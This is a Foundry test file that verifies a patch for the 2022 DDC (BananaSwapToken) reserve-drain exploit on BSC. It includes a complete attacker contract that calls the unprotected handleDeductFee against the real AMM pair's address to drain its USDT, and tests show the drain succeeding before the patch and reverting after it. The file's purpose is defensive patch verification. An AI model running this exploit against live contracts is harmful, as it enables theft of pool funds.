// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the DDC (BananaSwapToken) pool-reserve drain (BSC, 2022-08-28).
//
// The fix (patch/fix.diff): handleDeductFee() requires msg.sender == address(this). The
// token's own transfer paths call it as this.handleDeductFee(...) and keep working; an
// outside caller can no longer debit an arbitrary `from` (the AMM pair) by an arbitrary
// `feeAmount`. The patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/...) compiled with the on-chain contract's exact compiler settings; it is
// built by crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM
// Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2022-08-DDC_exp --match-path test/DDC_patch.sol -vv

interface IERC20Like {
    function balanceOf(address owner) external view returns (uint256);
    function approve(address spender, uint256 value) external returns (bool);
}

interface IDDC is IERC20Like {
    function handleDeductFee(uint8 actionType, uint256 feeAmount, address from, address user) external;
}

interface IRouterLike {
    function swapExactTokensForTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

interface IPairLike {
    function sync() external;
}

IERC20Like constant WBNB = IERC20Like(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
IRouterLike constant ROUTER = IRouterLike(0x22Dc25866BB53c52BAfA6cB80570FC83FC7dd125);
IERC20Like constant USDT = IERC20Like(0x55d398326f99059fF775485246999027B3197955);
IDDC constant DDC = IDDC(0x443195AA3a4357242a7427Fc8ce5f20c1E71fcB1);
address constant PAIR = 0x4EFdcabA42cC31cF5198ec99BDC025aff1e32Bb0;

/// The DeFiHackLabs attack from test/DDC_exp.sol (testExploit/BuyDDC/SellDDC), moved into
/// its own contract so it can run against both versions.
contract DDCAttacker {
    function attack() external payable {
        address(WBNB).call{value: 0.1 ether}("");
        _buyDDC();
        uint256 pairReserve = DDC.balanceOf(PAIR);
        uint256 amount = pairReserve - 1;
        DDC.handleDeductFee(0, amount, PAIR, address(this));
        IPairLike(PAIR).sync();
        _sellDDC();
    }

    function _buyDDC() internal {
        WBNB.approve(address(ROUTER), type(uint256).max);
        address[] memory path = new address[](3);
        path[0] = address(WBNB);
        path[1] = address(USDT);
        path[2] = address(DDC);
        ROUTER.swapExactTokensForTokens(WBNB.balanceOf(address(this)), 0, path, address(this), block.timestamp);
        DDC.approve(address(ROUTER), type(uint256).max);
    }

    function _sellDDC() internal {
        address[] memory path = new address[](2);
        path[0] = address(DDC);
        path[1] = address(USDT);
        ROUTER.swapExactTokensForTokens(DDC.balanceOf(address(this)), 0, path, address(this), block.timestamp);
    }

    receive() external payable {}
}

/// An honest trader: buys DDC with WBNB through the router, then sells it for USDT.
contract HonestTrader {
    function buy() external payable {
        address(WBNB).call{value: msg.value}("");
        WBNB.approve(address(ROUTER), type(uint256).max);
        address[] memory path = new address[](3);
        path[0] = address(WBNB);
        path[1] = address(USDT);
        path[2] = address(DDC);
        ROUTER.swapExactTokensForTokens(WBNB.balanceOf(address(this)), 0, path, address(this), block.timestamp);
    }

    function sell() external {
        DDC.approve(address(ROUTER), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(DDC);
        path[1] = address(USDT);
        ROUTER.swapExactTokensForTokens(DDC.balanceOf(address(this)), 0, path, address(this), block.timestamp);
    }
}

contract DDCPatchTest is Test {
    uint256 constant SEED = 0.1 ether;
    string constant PATCHED_RUNTIME = "patch/runtime/0x443195aa3a4357242a7427fc8ce5f20c1e71fcb1.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 20_840_079);
        vm.label(address(DDC), "BananaSwapToken (DDC)");
        vm.label(PAIR, "DDC/USDT pair");
    }

    function _applyPatch() internal {
        bytes memory code = vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME)));
        vm.etch(address(DDC), code);
    }

    /// Control: the unpatched token lets anyone drain the pair's USDT.
    function test_vulnerable_exploitDrainsPair() public {
        uint256 pairUsdtBefore = USDT.balanceOf(PAIR);
        DDCAttacker attacker = new DDCAttacker();
        vm.deal(address(this), SEED);
        attacker.attack{value: SEED}();
        uint256 profit = USDT.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker USDT", profit, 18);
        emit log_named_decimal_uint("vulnerable: pair USDT before", pairUsdtBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair USDT after", USDT.balanceOf(PAIR), 18);
        assertGt(profit, 100_000 ether, "vulnerable token should let the pair be drained");
    }

    /// The patched token: the same attack reverts at handleDeductFee; the pool is untouched.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 pairUsdtBefore = USDT.balanceOf(PAIR);
        uint256 pairDdcBefore = DDC.balanceOf(PAIR);
        DDCAttacker attacker = new DDCAttacker();
        vm.deal(address(this), SEED);

        vm.expectRevert(bytes("Not self"));
        attacker.attack{value: SEED}();

        emit log_named_decimal_uint("patched: pair USDT before", pairUsdtBefore, 18);
        emit log_named_decimal_uint("patched: pair USDT after", USDT.balanceOf(PAIR), 18);
        emit log_named_decimal_uint("patched: pair DDC after", DDC.balanceOf(PAIR), 18);
        assertEq(USDT.balanceOf(address(attacker)), 0, "attacker gets no USDT");
        assertEq(USDT.balanceOf(PAIR), pairUsdtBefore, "pair keeps its USDT");
        assertEq(DDC.balanceOf(PAIR), pairDdcBefore, "pair keeps its DDC");

        // Even a direct call on the pair (no attacker contract) is refused.
        vm.expectRevert(bytes("Not self"));
        DDC.handleDeductFee(0, pairDdcBefore - 1, PAIR, address(this));
    }

    /// The patch keeps trading working: buy and sell fees still flow through the token's
    /// own this.handleDeductFee(...) self-calls.
    function test_patched_buyAndSellStillWork() public {
        _applyPatch();
        HonestTrader trader = new HonestTrader();
        vm.deal(address(this), 1 ether);

        uint256 pairDdcBefore = DDC.balanceOf(PAIR);
        trader.buy{value: 1 ether}();
        uint256 bought = DDC.balanceOf(address(trader));
        emit log_named_decimal_uint("patched: DDC bought for 1 BNB", bought, 18);
        assertGt(bought, 0, "buy delivers DDC");
        // the pair sent out more than the trader received: the buy fee was taken
        assertGt(pairDdcBefore - DDC.balanceOf(PAIR), bought, "buy fee deducted");

        trader.sell();
        uint256 usdtOut = USDT.balanceOf(address(trader));
        emit log_named_decimal_uint("patched: USDT from selling it back", usdtOut, 18);
        assertEq(DDC.balanceOf(address(trader)), 0, "all DDC sold");
        assertGt(usdtOut, 0, "sell pays USDT");
    }
}
